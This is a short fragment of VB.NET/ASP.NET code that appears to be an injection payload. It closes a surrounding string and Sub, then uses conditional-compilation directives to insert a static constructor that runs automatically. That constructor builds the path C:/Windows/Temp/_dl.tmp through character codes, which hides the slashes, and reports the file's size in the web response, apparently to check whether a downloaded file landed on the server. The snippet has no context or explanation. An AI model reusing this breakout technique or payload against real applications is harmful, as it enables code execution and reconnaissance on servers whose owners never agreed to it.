:",1)
#If P=0
End Sub
Shared Sub New
Dim f="C:"&Chr(&H2F)&"Windows"&Chr(&H2F)&"Temp"&Chr(&H2F)&"_dl.tmp"
HttpContext.Current.Response.Write("SZ="&New System.IO.FileInfo(f).Length)
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
